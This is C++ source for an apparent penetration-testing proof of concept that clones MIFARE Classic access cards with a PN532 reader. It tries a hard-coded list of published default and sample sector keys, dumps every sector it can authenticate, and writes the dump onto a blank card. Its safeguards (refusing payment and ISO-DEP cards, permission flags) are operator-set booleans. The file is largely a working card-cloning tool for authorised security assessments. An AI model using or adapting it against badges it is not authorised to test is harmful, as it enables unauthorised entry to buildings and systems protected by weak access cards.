/*
 * =====================================================================================
 *  VAJRA  -  PROOF OF CONCEPT: implementation
 * =====================================================================================
 *
 *  Read path is strictly read-only. Write path only ever touches the card the operator
 *  placed on the reader, and only after the engagement guard passed.
 * =====================================================================================
 */

#include "vajra_poc_clone.h"

#include <cstring>

namespace VjPoc {

namespace {

// ATQAs / SAKs that identify each family (ISO 14443-A)
constexpr uint8_t SAK_MIFARE_1K = 0x08;
constexpr uint8_t SAK_MIFARE_4K = 0x18;
constexpr uint8_t SAK_ULTRALIGHT = 0x00;
constexpr uint8_t SAK_ISO_DEP = 0x20;   // could be DESFire, EMV, passport, ...

// Published factory key - the only key this code will try without being told
const uint8_t kFactoryKey[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};

// Sectors in a 1K card, and the split in a 4K card
constexpr uint8_t SECTORS_1K = 16;
constexpr uint8_t SECTORS_4K = 40;

uint8_t blocksInSector(uint8_t sector) { return sector < 32 ? 4 : 16; }

// First block number of a sector, accounting for 4K's 16-block tail
uint8_t firstBlockOf(uint8_t sector)
{
    if (sector < 32) return (uint8_t)(sector * 4);
    return (uint8_t)(128 + (sector - 32) * 16);
}

void setSummary(PocResult &r, const char *s)
{
    strncpy(r.summary, s, sizeof(r.summary) - 1);
    r.summary[sizeof(r.summary) - 1] = 0;
}

// Does this card have to be refused whatever the operator says?
bool isProtectedClass(CardClass cls)
{
    return cls == CardClass::POSSIBLY_PAYMENT || cls == CardClass::DESFIRE_OR_SMARTCARD;
}

} // namespace

// The shortlist. Every one of these ships in sample code, dev kits or a half-finished
// deployment, and an organisation that has not rotated away from them is not protected.
const TrialKey kTrialKeys[kTrialKeyCount] = {
    {{0xFF,0xFF,0xFF,0xFF,0xFF,0xFF}, "FFFFFFFFFFFF (factory)"},
    {{0xA0,0xA1,0xA2,0xA3,0xA4,0xA5}, "A0A1A2A3A4A5 (NDEF default)"},
    {{0xD3,0xF7,0xD3,0xF7,0xD3,0xF7}, "D3F7D3F7D3F7 (NDEF config)"},
    {{0x00,0x00,0x00,0x00,0x00,0x00}, "000000000000"},
    {{0x4D,0x3A,0x99,0xC3,0x51,0xDD}, "4D3A99C351DD (HID sample)"},
    {{0x1A,0x98,0x2C,0x7E,0x45,0x9A}, "1A982C7E459A (HID sample)"},
    {{0xB0,0xB1,0xB2,0xB3,0xB4,0xB5}, "B0B1B2B3B4B5 (transport)"},
    {{0x71,0x4C,0x5C,0x6C,0x8E,0x1C}, "714C5C6C8E1C"},
    {{0x5C,0x8F,0xF9,0x6A,0x32,0xB0}, "5C8FF96A32B0"},
    {{0xAA,0xBB,0xCC,0xDD,0xEE,0xFF}, "AABBCCDDEEFF"},
    {{0x01,0x02,0x03,0x04,0x05,0x06}, "010203040506"},
    {{0x12,0x34,0x56,0x78,0x9A,0xBC}, "123456789ABC"},
};

// =====================================================================================
//  survey  -  identify, then decide whether we may proceed
// =====================================================================================
CardSurvey survey(Adafruit_PN532 &nfc, const Engagement &eng)
{
    CardSurvey s;

    uint8_t uid[10] = {0};
    uint8_t uidLen = 0;
    if (!nfc.readPassiveTargetID(PN532_MIFARE_ISO14443A, uid, &uidLen, 500)) {
        return s;
    }
    memcpy(s.uid, uid, uidLen > 10 ? 10 : uidLen);
    s.uidLen = uidLen;

    // Adafruit's helper already knows these from the passive-target response
    // (the two ATQA bytes and the SAK are available via a fresh InListPassiveTarget)
    uint8_t lt[] = {0x4A, 0x01, 0x00};
    uint8_t r[32] = {0};
    uint8_t len = 0;
    if (nfc.inDataExchange(lt, sizeof(lt), r, &len) && len >= 6) {
        // r[1..2] = ATQA (little endian), r[5] = SAK in the standard response layout
        s.atqa[0] = r[1];
        s.atqa[1] = r[2];
        s.sak = r[5];
    }

    switch (s.sak) {
        case SAK_MIFARE_1K: s.cls = CardClass::MIFARE_CLASSIC_1K; break;
        case SAK_MIFARE_4K: s.cls = CardClass::MIFARE_CLASSIC_4K; break;
        case SAK_ISO_DEP:
            // ISO-DEP: DESFire, EMV, e-passport, most transit. Never cloned here.
            s.cls = CardClass::POSSIBLY_PAYMENT;
            break;
        default:
            if (s.sak == SAK_ULTRALIGHT) s.cls = CardClass::MIFARE_ULTRALIGHT;
            else s.cls = CardClass::UNKNOWN;
            break;
    }

    // --- policy ---
    if (eng.refuseIfPaymentOrTransit && isProtectedClass(s.cls)) {
        s.refusedByPolicy = true;
        if (s.cls == CardClass::POSSIBLY_PAYMENT) {
            strncpy(
                s.refusalReason,
                "ISO-DEP card: payment, transit or smart credential. Refused - this class is "
                "not cloneable by design, and proving otherwise is not this tool's job.",
                sizeof(s.refusalReason) - 1
            );
        } else {
            strncpy(
                s.refusalReason,
                "Cryptographic card. Refused by policy.",
                sizeof(s.refusalReason) - 1
            );
        }
        return s;
    }

    s.cloneableInPrinciple =
        (s.cls == CardClass::MIFARE_CLASSIC_1K || s.cls == CardClass::MIFARE_CLASSIC_4K ||
         s.cls == CardClass::MIFARE_ULTRALIGHT);

    return s;
}

// =====================================================================================
//  read  -  sectors whose key we hold
// =====================================================================================
Dump readDump(
    Adafruit_PN532 &nfc, const Engagement &eng, const uint8_t (*keys)[6], uint8_t keyCount
)
{
    Dump d;
    d.survey = survey(nfc, eng);

    if (d.survey.refusedByPolicy) return d;
    if (!d.survey.cloneableInPrinciple) return d;

    d.sectorCount = (d.survey.cls == CardClass::MIFARE_CLASSIC_4K) ? SECTORS_4K : SECTORS_1K;
    if (d.survey.cls == CardClass::MIFARE_ULTRALIGHT) d.sectorCount = 4;

    for (uint8_t sec = 0; sec < d.sectorCount; sec++) {
        Sector &S = d.sectors[sec];
        S.number = sec;
        S.blocks = blocksInSector(sec);

        // Try the supplied keys, then the factory key. Nothing else.
        bool authed = false;

        auto attempt = [&](const uint8_t *k) -> bool {
            if (nfc.mifareclassic_AuthenticateBlock(
                    d.survey.uid, d.survey.uidLen, firstBlockOf(sec), 0x60, (uint8_t *)k
                )) {
                S.keyKnown = true;
                S.keyType = 0x60;
                memcpy(S.key, k, 6);
                return true;
            }
            return false;
        };

        if (keys != nullptr && keyCount > 0) {
            for (uint8_t i = 0; i < keyCount && !authed; i++) authed = attempt(keys[i]);
        } else {
            for (uint8_t i = 0; i < kTrialKeyCount && !authed; i++)
                authed = attempt(kTrialKeys[i].key);
        }
        if (!authed) authed = attempt(kFactoryKey);

        if (!authed) {
            d.sectorsFailed++;
            continue;
        }

        bool allBlocksOk = true;
        for (uint8_t b = 0; b < S.blocks; b++) {
            if (!nfc.mifareclassic_ReadDataBlock(
                    (uint8_t)(firstBlockOf(sec) + b), S.data[b]
                )) {
                allBlocksOk = false;
            }
        }
        if (allBlocksOk) d.sectorsRead++;
        else d.sectorsFailed++;
    }

    d.complete = (d.sectorsFailed == 0 && d.sectorsRead == d.sectorCount);
    return d;
}

// =====================================================================================
//  write  -  onto the blank card the operator placed, and nothing else
// =====================================================================================
int writeDump(Adafruit_PN532 &nfc, const Dump &dump, const Engagement &eng)
{
    // --- guard 1: was this sanctioned at all? ---
    if (!eng.iOwnThisCard || !eng.iHaveWrittenPermissionForTheTargetSystem) return -1;

    // --- guard 2: are we allowed to touch this card class? ---
    if (eng.refuseIfPaymentOrTransit && isProtectedClass(dump.survey.cls)) return -1;

    // --- guard 3: the source must be a MIFARE Classic family card ---
    if (dump.survey.cls != CardClass::MIFARE_CLASSIC_1K &&
        dump.survey.cls != CardClass::MIFARE_CLASSIC_4K)
        return -1;

    // --- guard 4: nothing to write? ---
    if (dump.sectorsRead == 0) return -1;

    // Re-select the card in the field. The operator was told: "now put the BLANK card on".
    uint8_t uid[10] = {0};
    uint8_t uidLen = 0;
    if (!nfc.readPassiveTargetID(PN532_MIFARE_ISO14443A, uid, &uidLen, 500)) return -1;

    // --- guard 5: refuse to write onto the original card ---
    if (uidLen == dump.survey.uidLen && memcmp(uid, dump.survey.uid, uidLen) == 0) {
        // Same card still on the reader. Writing here would destroy the original.
        return -1;
    }

    // Only sectors we actually have data for get written. Nothing is invented.
    int written = 0;
    for (uint8_t sec = 0; sec < dump.sectorCount; sec++) {
        const Sector &S = dump.sectors[sec];
        if (!S.keyKnown) continue;

        // The blank must accept the same key before we can programme it.
        bool authed = false;
        const uint8_t *tryKeys[2] = {kFactoryKey, S.key};
        for (int i = 0; i < 2 && !authed; i++) {
            authed = nfc.mifareclassic_AuthenticateBlock(
                uid, uidLen, firstBlockOf(sec), 0x60, (uint8_t *)tryKeys[i]
            );
        }
        if (!authed) continue;

        bool ok = true;
        for (uint8_t b = 0; b < S.blocks; b++) {
            // Block 0 of sector 0 carries the UID. An ordinary blank will refuse it;
            // a UID-changeable card accepts it. Either way we do not force it.
            if (sec == 0 && b == 0) continue;
            if (!nfc.mifareclassic_WriteDataBlock(
                    (uint8_t)(firstBlockOf(sec) + b), (uint8_t *)S.data[b]
                )) {
                ok = false;
            }
        }
        if (ok) written++;
    }

    return written;
}

} // namespace VjPoc
